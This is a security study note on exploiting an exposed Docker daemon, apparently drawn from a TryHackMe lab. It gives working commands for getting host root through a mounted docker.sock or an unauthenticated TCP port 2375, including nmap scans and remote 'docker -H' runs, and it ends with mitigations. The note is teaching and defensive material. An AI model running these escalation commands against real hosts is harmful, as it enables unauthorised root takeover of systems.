---
title: "Exposed Docker Daemon"
created: 2026-03-11
updated: 2026-12-24
type: technique
tags: [containers, devsecops, exploitation, linux, technique]
---

Whoever can talk to the [[Docker Daemon]] can start a container that mounts the host's root file system, so access to the Docker API equals root on the host.

## Unix Socket

By default the daemon listens only on `/var/run/docker.sock`, owned by root and the `docker` group. Two common ways in:

- Your user is in the `docker` group (`id`)
- The socket was mounted into a container you control (`ls -l /var/run/docker.sock`), typical of CI runners and management tools

Mount the host file system and `chroot` into it:

```bash
docker run -v /:/mnt --rm -it alpine chroot /mnt sh
```

![A container with the Docker socket mounted asks the daemon for a new container with the host disk inside, and gets a root shell with the files of the host](../../Attachments/figures/docker-socket-escape.svg)

If the host has no internet access, use an image from `docker images`. If the `docker` client is missing, the API answers plain HTTP over the socket:

```bash
curl --unix-socket /var/run/docker.sock http://localhost/version
```

Mounting the socket read-only doesn't help: requests can still be sent through it.

## TCP Socket

An administrator can also make the daemon listen on the network. The convention is port **2375** without TLS and **2376** with TLS. Neither is open by default. Without TLS there is no authentication at all:

```bash
nmap -sV -p 2375,2376 <target>
curl http://<target>:2375/version
docker -H tcp://<target>:2375 ps
docker -H tcp://<target>:2375 run -v /:/mnt --rm -it alpine chroot /mnt sh
```

Docker deprecated unauthenticated TCP in version 26. Version 29 still starts with it, but logs that a future release will refuse.

## Mitigation

- Keep the default Unix socket, and treat `docker` group membership as root access
- For remote use, choose SSH contexts or mutual TLS ([[Docker Daemon]])
- Don't mount the socket into containers. If a tool must have it, put an authorising proxy in between
- Run the daemon rootless where possible, so a takeover gives an unprivileged user

## Related Notes

- [[Docker Daemon]] — securing remote access
- [[Container Capabilities]] / [[Abusing Namespaces]] — escapes from inside a container

## References

- [Docker Docs: Docker daemon attack surface](https://docs.docker.com/engine/security/)
- [Docker Docs: configure remote access for the daemon](https://docs.docker.com/engine/daemon/remote-access/)
- [Docker Docs: deprecated features, unauthenticated TCP connections](https://docs.docker.com/engine/deprecated/)
- Based on: TryHackMe, [*Container Vulnerabilities*](https://tryhackme.com/room/containervulnerabilitiesDG)
